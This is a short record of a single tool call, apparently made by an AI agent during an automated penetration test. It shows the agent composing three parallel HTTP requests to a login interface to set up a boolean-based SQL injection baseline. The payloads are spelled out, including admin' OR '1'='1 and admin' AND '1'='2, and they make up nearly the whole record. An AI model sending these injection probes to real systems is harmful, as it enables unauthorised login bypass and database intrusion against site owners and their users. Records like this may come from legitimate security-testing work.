# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 三组并行请求建立TRUE/FALSE判定基线

## Params

```json
{"@action":"tool_compose","human_readable_thought":"三组并行请求建立TRUE/FALSE判定基线","identifier":"sqli_baseline_three_requests","next_movements":[{"content":"向登录接口发送三组请求建立content-based判定基线","id":"sqli_baseline","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"baseline_false_normal\",\"tool_name\":\"do_http_request\",\"call_intent\":\"发送正常错误凭据 username=admin\u0026password=wrongpass\u0026submit=submit 建立FALSE基线响应\",\"depends_on\":[]},{\"call_id\":\"baseline_true_closure\",\"tool_name\":\"do_http_request\",\"call_intent\":\"发送逻辑闭合payload username=admin' OR '1'='1\u0026password=anything\u0026submit=submit 建立候选TRUE响应\",\"depends_on\":[]},{\"call_id\":\"baseline_false_and\",\"tool_name\":\"do_http_request\",\"call_intent\":\"发送 admin' AND '1'='2\u0026password=anything\u0026submit=submit 确认AND逻辑返回FALSE特征\",\"depends_on\":[]}]"}
```

